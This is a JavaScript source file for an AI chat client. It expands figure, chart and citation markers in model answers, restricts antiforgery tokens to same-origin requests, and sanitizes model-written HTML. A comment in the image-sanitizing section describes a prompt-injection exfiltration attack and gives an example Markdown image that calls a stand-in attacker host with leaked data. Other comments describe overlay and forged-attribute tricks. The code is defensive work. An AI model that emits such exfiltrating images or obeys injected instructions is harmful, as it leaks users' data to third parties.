/*
 * Markers the host expands on the model's behalf.
 *
 * Retrieval hands the model a short label such as [fig:1] rather than a figure's address, because a model
 * asked to reproduce a long opaque identifier reproduces its shape and varies the digits instead --
 * producing addresses that look right and resolve to nothing. The model therefore never types an address,
 * and this turns the label it does type back into the picture.
 *
 * The chart tool works the same way from the other end: it hands back a [chart:{...}] marker and asks for it
 * verbatim, and the host turns that marker into a canvas. Reading a marker is a statement about a string, so
 * it lives here; drawing one is not, so each surface still does its own drawing.
 *
 * Loaded on its own so every chat surface shares one implementation: the two shared chat scripts and the
 * MVC chat-interaction view, which renders its markdown with its own inline marked setup.
 */
window.CoreAIChatMarkers = window.CoreAIChatMarkers || (function () {
    'use strict';

    // Used when a figure has no caption, so the image is still announced as something.
    const defaultImageAltText = 'Figure';

    /*
     * Makes a caption safe to sit inside the alt text of ![alt](link).
     *
     * Captions really do contain brackets, and an unescaped one closes the alt text early: a caption of
     * "Figure 2 (revised) [draft]" would end the image after "Figure 2 (revised) " and leave the rest of the
     * syntax on the page as markup. Parentheses are harmless there, only the brackets are. A caption that spans
     * lines would end the paragraph the image lives in, so its whitespace is collapsed to single spaces.
     */
    function escapeImageAltText(title) {
        const text = typeof title === 'string' ? title.replace(/\s+/g, ' ').trim() : '';

        if (!text) {
            return defaultImageAltText;
        }

        // The backslash is escaped as well, or a caption ending in one would escape the bracket that closes
        // the alt text and the image would swallow the rest of the line.
        return text.replace(/[\\[\]]/g, '\\$&');
    }

    // Escapes a literal for use inside a regular expression.
    function escapeRegExp(text) {
        return text.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    }

    /*
     * Makes a link safe to sit inside the destination of ![alt](link): the few characters that would end the
     * destination early are percent-encoded, which leaves the URL addressing the same resource. The link is
     * still run through sanitizeUrl by the image renderer, so this is about parsing, not about safety.
     */
    function encodeImageLink(link) {
        return link.replace(/[\s()<>"\\]/g, function (character) {
            return '%' + character.charCodeAt(0).toString(16).toUpperCase().padStart(2, '0');
        });
    }

    /*
     * Returns the content with every marker the reference map describes as a servable image replaced by
     * markdown image syntax, so the ordinary image renderer draws it with its thumbnail, its download button
     * and its size cap. Pure: nothing here touches the DOM or the message.
     *
     * A marker is replaced only when its reference is an image and carries a link. Anything else is left
     * exactly as written -- a marker the model invented for a figure that was never in the results, or one
     * whose picture the host cannot serve, reaches the reader as the few characters the model typed rather
     * than as a broken image.
     *
     * Each picture is drawn once per message, where it is first mentioned. Models repeat the line of markers
     * a tool asked them to write -- once where they introduce the preview, again where they sum up -- and
     * drawing every occurrence showed each page of a three-page document twice. A later mention of the same
     * marker, or of another marker for the same picture, is dropped rather than left as raw text.
     */
    function expandImageMarkers(content, references) {
        if (typeof content !== 'string' || !content) {
            return typeof content === 'string' ? content : '';
        }

        if (!references || typeof references !== 'object') {
            return content;
        }

        const images = new Map();

        for (const marker of Object.keys(references)) {
            const reference = references[marker];

            if (!marker || !reference || typeof reference !== 'object') {
                continue;
            }

            if ((reference.isImage ?? reference.IsImage) !== true) {
                continue;
            }

            const rawLink = reference.link ?? reference.Link;
            const link = typeof rawLink === 'string' ? rawLink.trim() : '';

            if (!link) {
                continue;
            }

            images.set(marker, {
                link: link,
                image: `![${escapeImageAltText(reference.title ?? reference.Title)}](${encodeImageLink(link)})`,
            });
        }

        if (images.size === 0) {
            return content;
        }

        // A smaller model dresses the marker up as the markdown it was told not to write --
        // "![Page 1][fig:1]", "![Page 1]([fig:1])", "![fig:1]", "[fig:1](page1.png)" -- and the reader saw
        // "!Page 1" as text where the picture should be. Each of those is the marker, so it is put back to the
        // bare marker before anything is drawn.
        let normalized = content;

        for (const marker of images.keys()) {
            const escaped = escapeRegExp(marker);
            const inner = escapeRegExp(marker.slice(1, -1));

            normalized = normalized
                .replace(new RegExp('!\\[[^\\]\\n]*\\]\\(\\s*\\[?' + inner + '\\]?\\s*\\)', 'g'), marker)
                .replace(new RegExp('!\\[[^\\]\\n]*\\]' + escaped, 'g'), marker)
                .replace(new RegExp(escaped + '\\([^)\\s]*\\)', 'g'), marker)
                .replace(new RegExp('!(?=' + escaped + ')', 'g'), '');
        }

        // One pass over every marker at once, so "first mention" means first in the text rather than first in
        // the map. The markers are bracketed, so [fig:1] cannot match inside [fig:11]; the longer ones are
        // tried first all the same.
        const pattern = new RegExp([...images.keys()]
            .sort(function (left, right) { return right.length - left.length; })
            .map(escapeRegExp)
            .join('|'), 'g');
        const drawn = new Set();

        // Through a replacer function, so a '$' in a caption or a link is not read as a replacement pattern.
        return normalized.replace(pattern, function (marker) {
            const entry = images.get(marker);

            if (drawn.has(entry.link)) {
                return '';
            }

            drawn.add(entry.link);

            return entry.image;
        });
    }

    // The marker the chart tool emits and asks the model to repeat verbatim, braces and all.
    const chartMarkerPrefix = '[chart:';

    // What a citation the model typed opens with. The reference map is keyed by the whole marker, so this is
    // also how a rewritten one is put back together.
    const citationMarkerPrefix = '[doc:';

    /*
     * How much text may sit between "[doc:" and its "]" before it stops being a citation.
     *
     * A list of reference numbers is short: even ten of them, written the long way, is under a hundred
     * characters. The limit is what keeps the work per marker fixed, and so the whole pass linear -- without
     * it, an opening bracket whose "]" is thousands of characters away is examined in full, and a paragraph
     * full of such openings is examined once per opening.
     */
    const maxCitationMarkerLength = 512;

    function isMarkerWhitespace(character) {
        return character === ' ' || character === '\n' || character === '\r' || character === '\t';
    }

    /*
     * Reads the marker that begins at startIndex, or returns null when what begins there is not one.
     *
     * The configuration is JSON and JSON nests, so the end of the object is found by counting braces rather
     * than by a regular expression: an expression that stopped at the first '}' would truncate every chart
     * whose options carry an object of their own, which is all of them. The count has to know when it is
     * inside a string as well -- an axis label really does read "Q1 { Q2", and a counter blind to strings
     * would end the object in the middle of the label and hand the renderer a fragment. Escapes are tracked
     * for the same reason, so a \" inside a label does not look like the end of it.
     */
    function readChartMarkerAt(text, startIndex) {
        let index = startIndex + chartMarkerPrefix.length;

        while (index < text.length && isMarkerWhitespace(text[index])) {
            index++;
        }

        if (index >= text.length || text[index] !== '{') {
            return null;
        }

        const jsonStart = index;
        let depth = 0;
        let inString = false;
        let escaped = false;

        for (; index < text.length; index++) {
            const character = text[index];

            if (inString) {
                if (escaped) {
                    escaped = false;
                } else if (character === '\\') {
                    escaped = true;
                } else if (character === '"') {
                    inString = false;
                }

                continue;
            }

            if (character === '"') {
                inString = true;
                continue;
            }

            if (character === '{') {
                depth++;
                continue;
            }

            if (character !== '}') {
                continue;
            }

            depth--;

            if (depth > 0) {
                continue;
            }

            const jsonEnd = index + 1;
            let closeIndex = jsonEnd;

            while (closeIndex < text.length && isMarkerWhitespace(text[closeIndex])) {
                closeIndex++;
            }

            // Only whitespace may sit between the object and the bracket that closes the marker. Hunting
            // further ahead for a ']' would let a marker whose bracket the model dropped reach the one
            // belonging to something else, and everything in between -- a paragraph of the answer, the next
            // marker -- would be swallowed into the span the caller removes from the text.
            if (closeIndex >= text.length || text[closeIndex] !== ']') {
                return null;
            }

            return {
                startIndex: startIndex,
                endIndex: closeIndex + 1,
                json: text.substring(jsonStart, jsonEnd)
            };
        }

        return null;
    }

    /*
     * Finds the first [chart:{...}] marker in the content and returns where it starts, where it ends and the
     * JSON between, or null when there is no marker. Pure: it knows nothing of canvases, element ids or
     * Chart.js, because the three chat surfaces draw a chart differently and agree only on what a marker is.
     *
     * Text that merely looks like a marker is not one, and none of these return a span: "[chart:" with no
     * object after it, an object whose braces never balance, an object the model never closed with ']'. Each
     * reaches the reader as the text the model typed, which is what the caller does with a null.
     */
    function findChartMarker(text) {
        if (typeof text !== 'string' || !text) {
            return null;
        }

        let searchFrom = 0;

        for (;;) {
            const start = text.indexOf(chartMarkerPrefix, searchFrom);

            if (start < 0) {
                return null;
            }

            const marker = readChartMarkerAt(text, start);

            if (marker) {
                return marker;
            }

            // Something that opened like a marker and was not one must not hide a real one further on, so the
            // search carries on past it rather than giving up at the first disappointment.
            searchFrom = start + 1;
        }
    }

    /*
     * Splits a citation marker the model wrote as one bracket into the separate markers it means.
     *
     * A reference is keyed by the literal string the model is asked to type -- "[doc:1]" -- and the renderer
     * replaces exactly that. Models routinely gather several into one bracket instead: "[doc:1, doc:2]". No
     * key matches that, so nothing is replaced and the reader is shown the raw marker in the middle of a
     * sentence, while the citations the model happened to write singly render correctly beside it.
     *
     * Rewriting the combined form into the separate markers is what makes the rest of the pipeline see them.
     * Both spellings are accepted, since a model that writes "[doc:1, doc:2]" will also write "[doc:1, 2]".
     * A lone "[doc:1]" is left exactly as it is.
     */
    function splitCombinedCitations(content) {
        if (typeof content !== 'string' || !content) {
            return '';
        }

        let result = '';
        let from = 0;

        // The closing bracket last searched for. A ']' found from an earlier position is still the next one
        // from here, because there was none in between -- so text like "[doc:x[doc:x[doc:x...]" is walked once
        // rather than rescanned from every false start, which would make the whole pass quadratic.
        let knownClose = -1;

        for (;;) {
            const start = content.indexOf(citationMarkerPrefix, from);

            if (start < 0) {
                return result + content.slice(from);
            }

            const end = knownClose >= start ? knownClose : content.indexOf(']', start);

            knownClose = end;

            if (end < 0) {
                // Nothing closes it, so nothing here is a marker. The rest is returned as it was written.
                return result + content.slice(from);
            }

            const numbers = end - start <= maxCitationMarkerLength
                ? readCitationNumbers(content.slice(start + citationMarkerPrefix.length, end))
                : null;

            if (!numbers) {
                // Whatever this opened, it was not a list of references. The search carries on from just
                // after the prefix rather than past the bracket, because the ']' that was found may belong to
                // a real marker further along -- "[doc:1, and later [doc:3, doc:4]" closes the second one, and
                // skipping to it would hide it.
                result += content.slice(from, start + citationMarkerPrefix.length);
                from = start + citationMarkerPrefix.length;

                continue;
            }

            // Rewritten whenever the bracket does not already read as the canonical marker: several numbers
            // in one bracket, or a single number carrying a locator the model appended. A bare "[doc:1]"
            // rewrites to itself, so it is passed through untouched rather than rebuilt.
            const canonical = numbers.map(function (number) { return citationMarkerPrefix + number + ']'; }).join('');
            const original = content.slice(start, end + 1);

            result += content.slice(from, start);
            result += canonical === original ? original : canonical;

            from = end + 1;
        }
    }

    /*
     * Reads the numbers out of the inside of a citation bracket, or returns null when it does not hold a list
     * of them.
     *
     * Deliberately not a regular expression over the whole bracket. The pattern that reads naturally --
     * optional spaces on both sides of each comma, repeated -- gives the engine several ways to match the same
     * text, and on a bracket that never closes it explores all of them: CodeQL flagged it as exponential, and
     * it was. A model writing "[doc:9, 9, 9, 9..." and forgetting the bracket is not a hostile act, and it is
     * a reader's own tab that stops responding.
     *
     * Splitting on the comma and checking each part on its own is linear, and each pattern below is anchored
     * over a single character class, so neither can backtrack at all.
     */
    /*
     * A locator a model appends to a citation instead of writing the bare marker it was asked for: "pages
     * 13-15", "page 4", "pp. 3-5", "pg 7". It is not a citation number and the reference map holds nothing
     * under it, so before this it made the whole marker unreadable and "[doc:1, pages 13-15]" reached the
     * reader as those characters.
     *
     * Dropped rather than rendered. The page a citation points at is already carried by the reference the
     * number resolves to, which is the one the host looked up rather than the one the model recalled.
     */
    const citationLocatorPattern = /^(?:pages?|pp?g?|pp)\.?\s*[\d\s‐-―,&+-]*$/i;

    function readCitationNumbers(interior) {
        const parts = interior.split(',');
        const numbers = [];

        for (let index = 0; index < parts.length; index++) {
            // Only the parts after the first may repeat the prefix: "[doc:1, doc:2]" and "[doc:1, 2]" are both
            // written by models, "[doc:doc:1]" is not.
            const part = index === 0 ? parts[index].trim() : parts[index].trim().replace(/^doc:\s*/, '');

            if (/^\d+$/.test(part)) {
                numbers.push(part);

                continue;
            }

            // A locator is allowed only after a number has been read, so "[doc:pages 3]" is still not a
            // citation -- something that names no document is not one whatever follows it.
            if (numbers.length > 0 && citationLocatorPattern.test(part)) {
                continue;
            }

            return null;
        }

        return numbers.length > 0 ? numbers : null;
    }

    /*
     * The identity of a citation as a reader meets it: the line it prints, and where it points.
     *
     * Retrieval returns one reference per chunk, so a single article that answered a question through three of
     * its chunks arrives as three references. Numbering those separately prints "1,2,3" over the sentence and
     * then lists the same title three times, which tells the reader there are three sources corroborating the
     * claim when there is one. Two references that would print the same line and lead to the same place are
     * one citation, and are numbered once.
     *
     * Case and surrounding whitespace are not part of the identity, because they are not part of what the
     * reader sees as different. Anything else -- a different title, a different page, a link to one figure
     * rather than another -- keeps the citations apart, since that is a distinction the reader can act on.
     */
    function citationIdentity(label, link) {
        const text = typeof label === 'string' ? label.replace(/\s+/g, ' ').trim().toLowerCase() : '';
        const target = typeof link === 'string' ? link.trim().toLowerCase() : '';

        // A null byte cannot occur in either part, so no pair of values can collide across the boundary:
        // without it, label "a" + link "bc" and label "ab" + link "c" would be the same identity.
        return text + ' ' + target;
    }

    /*
     * Collapses a run of identical citation markers into one.
     *
     * Once two references share a number, a sentence that cited both ends with that number twice over --
     * "1,1" -- which reads as a typo. Only an immediately repeated marker is removed: the same source cited
     * again later in the paragraph is a separate citation of it and keeps its marker.
     *
     * The marker is matched with whatever attributes it carries, because the number is what makes two of them
     * the same citation; a pattern written for a bare <sup> would silently stop collapsing the moment a
     * marker gained a tooltip.
     *
     * What separates the two markers is swallowed with them, because the model writes its own punctuation
     * between references -- "[ref1], [ref2]" -- and once both carry the same number that comma is left
     * between a number and itself, printing "1,1". Only a separator that was joining the two citations is
     * eaten: whitespace, a comma, or the marker the comma rule inserts. Anything else means the second
     * marker is a fresh citation later in the sentence, and it is left alone.
     */
    const citationSeparator = '(?:\\s*(?:,|<sup(?:\\s[^>]*)?>,<\\/sup>)?\\s*)';
    const repeatedCitationPattern = new RegExp(
        '(<sup(?:\\s[^>]*)?>(\\d+)<\\/sup>)(?:' + citationSeparator + '<sup(?:\\s[^>]*)?>\\2<\\/sup>)+', 'g');

    function collapseRepeatedCitations(html) {
        if (typeof html !== 'string' || !html) {
            return '';
        }

        return html.replace(repeatedCitationPattern, '$1');
    }

    /*
     * Puts a comma between two citation markers that ended up side by side, so "12" reads as two sources
     * rather than as the twelfth.
     *
     * Only the boundary between the markers is matched, so whatever attributes either one carries are left
     * untouched. The inserted marker is not itself rescanned, since a replace walks the string it was given.
     */
    function separateAdjacentCitations(html) {
        if (typeof html !== 'string' || !html) {
            return '';
        }

        return html.replace(/<\/sup><sup/g, '</sup><sup>,</sup><sup');
    }

    // Escapes the few characters that would end an HTML attribute early, so a caption containing a quote
    // cannot introduce markup of its own.
    function escapeAttributeValue(text) {
        return text.replace(/[&<>"']/g, function (character) {
            switch (character) {
                case '&': return '&amp;';
                case '<': return '&lt;';
                case '>': return '&gt;';
                case '"': return '&quot;';
                default: return '&#39;';
            }
        });
    }

    /*
     * The inline marker for a citation: its number, and the source it stands for as a tooltip.
     *
     * A bare number tells the reader only that something was cited, and answers which source it was by
     * making them look away from the sentence and match a number against a list underneath. Carrying the
     * label means the answer arrives where the question is asked. The list stays as it is, since a tooltip
     * is not reachable by keyboard and cannot be the only place the source appears.
     */
    function citationMarkerHtml(displayIndex, label) {
        const text = typeof label === 'string' ? label.replace(/\s+/g, ' ').trim() : '';

        if (!text) {
            return '<sup>' + displayIndex + '</sup>';
        }

        return '<sup title="' + escapeAttributeValue(text) + '">' + displayIndex + '</sup>';
    }

    // Deliberately small: pure functions over strings, for the hosts below and for the tests.
    return {
        expandImageMarkers: expandImageMarkers,
        findChartMarker: findChartMarker,
        citationIdentity: citationIdentity,
        splitCombinedCitations: splitCombinedCitations,
        collapseRepeatedCitations: collapseRepeatedCitations,
        separateAdjacentCitations: separateAdjacentCitations,
        citationMarkerHtml: citationMarkerHtml
    };
})();

/*
 * The antiforgery token the chat sends with the POSTs it makes (uploading and removing documents).
 *
 * Those endpoints validate the token of a request the browser authenticated on its own, which is what cookie
 * authentication does, so a page on another site cannot make a visitor's browser upload a file as them. The token goes
 * in the RequestVerificationToken header. It is read from, in order: the chat config's antiforgeryToken, a
 * <meta name="RequestVerificationToken" content="..."> tag, and the hidden __RequestVerificationToken field a form on
 * the page carries (Razor writes one with @Html.AntiForgeryToken() or any form tag helper). When there is none, no
 * header is sent: the request is then an anonymous or bearer-token one, and the server asks for no token.
 */
window.CoreAIAntiforgery = window.CoreAIAntiforgery || (function () {
    'use strict';

    const headerName = 'RequestVerificationToken';

    function readFromPage() {
        if (typeof document === 'undefined' || !document || typeof document.querySelector !== 'function') {
            return null;
        }

        const meta = document.querySelector('meta[name="' + headerName + '"]');

        if (meta && meta.content) {
            return meta.content;
        }

        const field = document.querySelector('input[name="__RequestVerificationToken"]');

        return field && field.value ? field.value : null;
    }

    function findToken(config) {
        if (config && typeof config.antiforgeryToken === 'string' && config.antiforgeryToken) {
            return config.antiforgeryToken;
        }

        return readFromPage();
    }

    // The token belongs to this site. Sent to another origin it would hand the page's token to a third party, and the
    // custom header would force a CORS preflight that server may not allow. An address that cannot be resolved is not sent.
    function isSameOrigin(url) {
        if (url === undefined || url === null) {
            return true;
        }

        try {
            const base = typeof document !== 'undefined' && document && document.baseURI ? document.baseURI : window.location.href;

            return new URL(url, base).origin === new URL(base).origin;
        } catch (error) {
            return false;
        }
    }

    // The headers of a fetch to the given address: the ones given, plus the token when there is one and the address is on
    // this site.
    function headers(config, extra, url) {
        const result = Object.assign({}, extra);
        const token = isSameOrigin(url) ? findToken(config) : null;

        if (token) {
            result[headerName] = token;
        }

        return result;
    }

    // Sets the token on an XMLHttpRequest that has been opened and not yet sent, when its address is on this site.
    function apply(request, config, url) {
        const token = isSameOrigin(url) ? findToken(config) : null;

        if (token && request && typeof request.setRequestHeader === 'function') {
            request.setRequestHeader(headerName, token);
        }
    }

    return {
        headerName: headerName,
        findToken: findToken,
        headers: headers,
        apply: apply
    };
})();

/*
 * Which Markdown images the chat draws.
 *
 * A model's answer is rendered as Markdown, and an image in it makes the browser fetch its address without a click.
 * Text the model was tricked into writing, or read out of a document it was given, can put what it knows in that
 * address -- ![](https://attacker.example/pixel?data=...) -- and the visitor's browser sends it as soon as the answer
 * is shown. So an image is only drawn when it comes from the page's own origin, from a host the page lists in
 * allowedImageHosts, or is a data or blob image, which makes no request. Any other image is shown as a plain link the
 * visitor has to choose to follow.
 *
 * allowedImageHosts is an array of host names: "images.example.com" matches that host, "*.example.com" matches its
 * subdomains (not the bare domain). Empty or missing means same-origin only. It is a chat config option on both chat
 * clients, so the host decides which sources it trusts.
 */
window.CoreAIImages = window.CoreAIImages || (function () {
    'use strict';

    const rawImageHook = 'afterSanitizeAttributes';
    // Elements and attributes that make the browser request an address when they are rendered, with no click: media and
    // its poster, tracks, SVG and MathML images, table backgrounds. DOMPurify keeps them by default. A form <input> is not listed
    // because the task-list checkbox has to stay; the hook below keeps checkboxes and removes every other input.
    // <img> is not listed because an allowed image has to stay; it is handled one by one in the hook below.
    const fetchingTags = ['style', 'video', 'audio', 'source', 'track', 'svg', 'math'];
    const fetchingAttributes = ['background', 'poster', 'srcset', 'lowsrc', 'dynsrc'];

    // The ids the chat gives the canvas of a chart it renders (ai-chat.js and chat-interaction.js: chat_chart_N, the MVC
    // chat-interaction view: ci_chart_N).
    const chartCanvasId = /^(?:chat|ci)_chart_\d+$/;

    // Declarations made of names, plain values, colons and semicolons: no url(), no function at all, no escape, no quote.
    const safeStyle = /^[\w\s:;.%#,-]*$/;

    // The only properties an answer's style keeps: size, spacing, text and color. Everything that takes an element out of
    // the flow, moves it from where the flow put it, hides it or stacks it over something else (position, top, left,
    // right, bottom, inset, transform, translate, opacity, z-index, float, margin below zero...) is dropped, because an
    // answer that stretched an invisible element over the page would take the user's next click. A <label> of the
    // answer's making would then press a real control of the page, and a link would open the answer's address.
    const allowedStyleProperties = new Set([
        'width', 'height', 'min-width', 'min-height', 'max-width', 'max-height',
        'margin', 'margin-top', 'margin-right', 'margin-bottom', 'margin-left',
        'padding', 'padding-top', 'padding-right', 'padding-bottom', 'padding-left',
        'display', 'text-align', 'vertical-align', 'white-space', 'word-break', 'overflow-wrap',
        'color', 'background-color', 'font-size', 'font-weight', 'font-style', 'line-height', 'text-decoration'
    ]);

    // A negative margin pulls an element over its neighbours, so margins (and paddings, which cannot be negative
    // anyway) keep only values with no minus sign.
    const spacingProperty = /^(?:margin|padding)(?:-(?:top|right|bottom|left))?$/;

    /*
     * The declarations of an answer's style attribute that it may keep, written back as a style, or '' when none may.
     * Nothing is kept from a style that does not pass safeStyle, since a style that can fetch is not trusted at all.
     */
    function safeStyleOf(style) {
        if (typeof style !== 'string' || !safeStyle.test(style)) {
            return '';
        }

        const kept = [];

        for (const declaration of style.split(';')) {
            const colon = declaration.indexOf(':');

            if (colon < 0) {
                continue;
            }

            const name = declaration.slice(0, colon).trim().toLowerCase();
            const value = declaration.slice(colon + 1).trim();

            if (!value || !allowedStyleProperties.has(name)) {
                continue;
            }

            if (spacingProperty.test(name) && value.indexOf('-') >= 0) {
                continue;
            }

            kept.push(name + ': ' + value + ';');
        }

        return kept.join(' ');
    }

    // Attributes that point at another element of the document by its id. An answer keeps no id of its own (see the
    // attribute hook below), so each of these could only name a control of the page: a <label for> of the answer's
    // making would press the page's own button or tick its own checkbox, a button's form would submit the page's form.
    const pageReferenceAttributes = ['for', 'form', 'formaction', 'list', 'popovertarget', 'popovertargetaction', 'commandfor', 'command'];

    // Form controls an answer may still contain. None may carry a name, so none can join a page form that the chat
    // happens to sit inside, or pass for one of the page's own settings.
    const formControlTags = ['INPUT', 'BUTTON', 'SELECT', 'TEXTAREA'];

    function withFetcherLimits(config) {
        const limited = Object.assign({}, config);

        limited.FORBID_TAGS = (config && config.FORBID_TAGS ? config.FORBID_TAGS : []).concat(fetchingTags);
        limited.FORBID_ATTR = (config && config.FORBID_ATTR ? config.FORBID_ATTR : []).concat(fetchingAttributes);

        return limited;
    }


    function escapeHtml(text) {
        return String(text == null ? '' : text)
            .replace(/&/g, '&amp;')
            .replace(/</g, '&lt;')
            .replace(/>/g, '&gt;')
            .replace(/"/g, '&quot;')
            .replace(/'/g, '&#39;');
    }

    // "https://Images.Example.com/path" and "images.example.com" are the same entry.
    function normalizeHost(entry) {
        if (typeof entry !== 'string') {
            return '';
        }

        return entry.trim().toLowerCase().replace(/^[a-z][a-z0-9+.-]*:\/\//, '').split(/[/?#]/)[0];
    }

    function defaultPort(url) {
        return url.protocol === 'https:' ? '443' : '80';
    }

    function hostMatches(url, entry) {
        const host = normalizeHost(entry);

        if (!host) {
            return false;
        }

        // An entry with a port names that port, and an address that leaves its port out means the scheme's default one;
        // an entry without a port matches the host on any port.
        const separator = host.lastIndexOf(':');
        const entryPort = separator > 0 ? host.slice(separator + 1) : null;
        const entryHost = separator > 0 ? host.slice(0, separator) : host;
        const candidate = url.hostname.toLowerCase();

        if (entryPort !== null && entryPort !== (url.port || defaultPort(url))) {
            return false;
        }

        if (entryHost.startsWith('*.')) {
            return candidate.endsWith(entryHost.slice(1)) && candidate.length > entryHost.length - 1;
        }

        return candidate === entryHost;
    }

    function pageAddress(options) {
        if (options && options.baseUrl) {
            return options.baseUrl;
        }

        // Relative addresses resolve against the document's base URL, which a <base> element can move away from the address.
        if (typeof document !== 'undefined' && document && document.baseURI) {
            return document.baseURI;
        }

        return window.location && window.location.href ? window.location.href : null;
    }

    function isAllowedSource(src, options) {
        if (typeof src !== 'string') {
            return false;
        }

        const address = src.trim();

        if (!address) {
            return false;
        }

        // A data image is the picture itself: it cannot ask the network for anything.
        if (/^data:image\//i.test(address)) {
            return true;
        }

        const base = pageAddress(options);

        if (!base) {
            return false;
        }

        let url;
        let page;

        try {
            url = new URL(address, base);
            page = new URL(base);
        } catch (error) {
            return false;
        }

        if (url.protocol === 'blob:') {
            return url.origin === page.origin;
        }

        if (url.protocol !== 'http:' && url.protocol !== 'https:') {
            return false;
        }

        if (url.origin === page.origin) {
            return true;
        }

        const hosts = options && Array.isArray(options.allowedHosts) ? options.allowedHosts : [];

        return hosts.some(function (entry) { return hostMatches(url, entry); });
    }

    // Only an address a visitor can safely follow is linked; anything else is shown as text.
    function isSafeLinkTarget(href) {
        return typeof href === 'string' && /^(https?:\/\/|\/(?!\/)|[^:]*$)/i.test(href.trim()) && !/^\s*(javascript|vbscript|data):/i.test(href);
    }

    // What replaces an image that is not allowed. The address stays visible and one click away, and nothing loads.
    function linkHtml(href, label) {
        const text = typeof label === 'string' && label.trim() ? label.trim() : (href || '');

        if (!isSafeLinkTarget(href) || !href) {
            return escapeHtml(text);
        }

        return '<a href="' + escapeHtml(href) + '" target="_blank" rel="noopener noreferrer">' + escapeHtml(text) + '</a>';
    }

    // The same replacement as an element, for an <img> the sanitizer finds in the answer's raw HTML.
    function linkElement(href, label) {
        const text = typeof label === 'string' && label.trim() ? label.trim() : (href || '');
        const linkable = isSafeLinkTarget(href) && !!href;
        const element = document.createElement(linkable ? 'a' : 'span');

        if (linkable) {
            element.setAttribute('href', href);
            element.setAttribute('target', '_blank');
            element.setAttribute('rel', 'noopener noreferrer');
        }

        element.textContent = text;

        return element;
    }

    /*
     * DOMPurify.sanitize for the HTML of an answer. An <img> the model wrote as raw HTML never goes through the
     * Markdown image renderer, so the same rule is applied here, while the sanitizer walks the elements. The hook is
     * registered for this one call only, so it never applies to the other things the page sanitizes.
     */
    function sanitize(purify, html, purifyConfig, options) {
        const hook = function (node) {
            if (!node || typeof node.tagName !== 'string') {
                return;
            }

            const tagName = node.tagName.toUpperCase();

            // A style can fetch with url(), image-set() and friends, and a CSS escape can spell any of them, and it can
            // lay an invisible element over the page. Only plain declarations of the allowed properties (such as the size
            // the chat gives its own images) are kept.
            if (typeof node.getAttribute === 'function' && node.getAttribute('style') !== null) {
                const style = safeStyleOf(node.getAttribute('style'));

                if (style) {
                    node.setAttribute('style', style);
                } else {
                    node.removeAttribute('style');
                }
            }

            if (typeof node.removeAttribute === 'function') {
                pageReferenceAttributes.forEach(function (name) {
                    node.removeAttribute(name);
                });
            }

            if (formControlTags.indexOf(tagName) >= 0) {
                node.removeAttribute('name');
            }

            // A button submits the form it sits in unless told otherwise, and the chat may sit inside a page form.
            if (tagName === 'BUTTON') {
                node.setAttribute('type', 'button');
            }

            // The only <input> in an answer is the disabled checkbox Markdown writes for a task list. Every other type (an
            // image button above all) can fetch or submit, so it is removed, and a checkbox keeps nothing that names an
            // address. It stays disabled, so it cannot be ticked into something a page form or a settings collector reads.
            if (tagName === 'INPUT') {
                if ((node.getAttribute('type') || '').toLowerCase() !== 'checkbox') {
                    node.remove();

                    return;
                }

                node.removeAttribute('src');
                node.setAttribute('disabled', '');

                return;
            }

            if (tagName !== 'IMG') {
                return;
            }

            node.removeAttribute('srcset');

            const src = node.getAttribute('src');

            if (!isAllowedSource(src, options)) {
                node.replaceWith(linkElement(src, node.getAttribute('alt')));
            }
        };

        // What an answer may not carry as an attribute. The chat scripts start a chat from any element that has a chat
        // configuration, and compile the configuration's messageTemplate, so an answer that wrote such an element would
        // run script on the page. The attributes are removed here, and the id the configuration's selectors point at
        // with them: a chat is mounted on an element found by its id, and an id of the answer's making would also shadow
        // the ids the page's own scripts look up. The one id kept is the canvas the chat itself writes for a chart,
        // which it finds again by that id.
        const attributeHook = function (node, data) {
            const name = data && data.attrName;

            if (typeof name !== 'string') {
                return;
            }

            if (name === 'id') {
                const isChartCanvas = node && typeof node.tagName === 'string'
                    && node.tagName.toUpperCase() === 'CANVAS'
                    && chartCanvasId.test(data.attrValue);

                if (!isChartCanvas) {
                    data.keepAttr = false;
                }

                return;
            }

            // data-agui-* marks the approval buttons the chat renders for a tool call, and data-webmcp-* what the page
            // tools outlined or leave alone; an answer may not forge either.
            if (name.startsWith('data-coreai-') || name.startsWith('data-chat-interaction-') || name.startsWith('data-agui-') || name.startsWith('data-webmcp-')) {
                data.keepAttr = false;
            }
        };

        purify.addHook(rawImageHook, hook);
        purify.addHook('uponSanitizeAttribute', attributeHook);

        try {
            return purify.sanitize(html, withFetcherLimits(purifyConfig));
        } finally {
            purify.removeHook(rawImageHook, hook);
            purify.removeHook('uponSanitizeAttribute', attributeHook);
        }
    }

    return {
        isAllowedSource: isAllowedSource,
        linkHtml: linkHtml,
        sanitize: sanitize
    };
})();

/*
 * Where a chat's own output is. The chat scripts start a chat from any element that is added to the page and carries a
 * chat configuration, which is right for the page's own markup and wrong for anything inside a message: an answer is
 * written by a model, and whatever it wrote must not be able to start a chat or choose its template. The sanitizer
 * removes the configuration from an answer; this is the second guard, so a configuration that got through (a host's own
 * sanitizer, a template that renders text some other way) still is not read.
 *
 * An element is inside a rendered message when it is inside one of the elements every message template renders, or inside
 * an element a chat is already mounted on. The second rule does not depend on a host's template, which may use none of
 * the default class names.
 */
window.CoreAIChatSurface = window.CoreAIChatSurface || (function () {
    'use strict';

    const renderedMessageSelector = '.ai-chat-messages, .ai-chat-message-item, .ai-chat-message-body';
    const mountedRoots = [];
    // How to end the chat that is mounted on an element.
    const endings = new Map();
    let removalObserver = null;

    /*
     * Marks the element a chat is mounted on. `end` ends that chat, and is called once the element has left the page: a
     * page that changes in place, such as a Blazor page, takes a chat away without a page load. Otherwise it would go on
     * unseen, and send the messages of its queue while the next page shows them as waiting.
     */
    function registerRoot(element, end) {
        // The chat that goes away saves its queue before the one that takes over reads it.
        endRemovedChats();

        if (!element || typeof element.contains !== 'function' || mountedRoots.indexOf(element) >= 0) {
            return;
        }

        mountedRoots.push(element);

        if (typeof end !== 'function') {
            return;
        }

        endings.set(element, end);

        if (!removalObserver && typeof MutationObserver !== 'undefined') {
            removalObserver = new MutationObserver(endRemovedChats);
            removalObserver.observe(document.body, { childList: true, subtree: true });
        }
    }

    function endRemovedChats() {
        endings.forEach(function (end, element) {
            if (element.isConnected) {
                return;
            }

            endings.delete(element);
            mountedRoots.splice(mountedRoots.indexOf(element), 1);
            end();
        });
    }

    function isInsideRenderedMessage(element) {
        if (!element) {
            return false;
        }

        if (typeof element.closest === 'function' && element.closest(renderedMessageSelector)) {
            return true;
        }

        return mountedRoots.some(function (root) {
            return root !== element && root.contains(element);
        });
    }

    /*
